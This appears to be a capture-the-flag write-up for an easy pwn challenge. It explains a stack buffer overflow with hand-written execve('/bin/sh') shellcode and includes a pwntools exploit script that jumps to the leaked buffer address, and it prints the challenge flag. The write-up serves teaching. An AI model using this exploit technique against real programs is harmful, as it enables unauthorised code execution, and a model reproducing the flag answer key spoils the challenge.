# Buffer Coding

| | |
|---|---|
| **Category** | Pwn |
| **Difficulty** | Easy |
| **Author** | Doubleraptor |
| **Phase** | Wave 1 |

**Challenge Description:**

> I wonder if you can code in the buffer...

---

*Using [`manual_exploit.py`](files/buffer-coding/manual_exploit.py)*
This is a buffer overflow into a shellcode exploit.

The offset can be found from the source code from char buffer[64]. This means the offset is 64 bytes (the buffer) + 8 bytes (the saved rbp).

The first part of the payload we send is the assembly code we use to execute execve(/bin/sh,0,0). Executing execve(/bin/sh,0,0) gives us the shell where we can then 'cat' the flag to view it.
The second part of the payload we send is used to fill the buffer until the return address which is the offset minus the length of the first part of the payload.
The third part of the payload is to overwrite the return address with the leaked buffer address which is the first address of the buffer.

The shellcode we used:

```asm
xor rdx, rdx
push rdx
mov rax, {u64(b'//bin/sh')}
push rax
mov rdi, rsp
xor rsi, rsi
mov rax, 0x3b
syscall
```

First, we zero `rdx` and push it to place a null terminator on the stack. We then move the hex value of `/bin/sh` into `rax` and push it before pointing `rdi` at the resulting string.
The execve(pathname, argv, envp) command takes in the value of rdi, rsi, and rdx respectively as its arguments.
We move the value of `rsp` into `rdi` to point it at `/bin/sh`, while the zeroed `rsi` and `rdx` supply null `argv` and `envp` pointers.
syscall runs execve when the value of rax is 0x3b which is why we moved 0x3b into rax.

Key idea: Overwriting the return address with the address of buffer itself causes the rip to jump to any bytes that are sitting in buffer — and if those bytes are machine code (shellcode), the CPU will start executing them.

*If you want to use shellcraft.sh (in [`auto_exploit.py`](files/buffer-coding/auto_exploit.py), shown below), you need to redirect the program to leak + a sufficient number of bytes (padding) before executing the shellcode since shellcraft.sh executes push instructions which writes downward into that padding otherwise it would overwrite its own code.*

```python
from pwn import *
from pathlib import Path

context.update(arch='amd64', os='linux')

binary = Path(__file__).resolve().parents[1] / 'dist' / 'vuln'
p = process(str(binary), cwd=str(binary.parent.parent))

p.recvuntil(b'here...: ')
leak = int(p.recvline().strip(), 16)

shellcode = asm(shellcraft.sh())

# RIP is at offset 72. Run code beginning immediately after it.
payload = b'A' * 72
payload += p64(leak + 80)
payload += shellcode

p.recvuntil(b'right?: ')
p.sendline(payload)

p.interactive()
```

## Flag

```text
GCTF26{L00k5_L1k3_17_W45_Pr377y_1mp0r74n7}
```
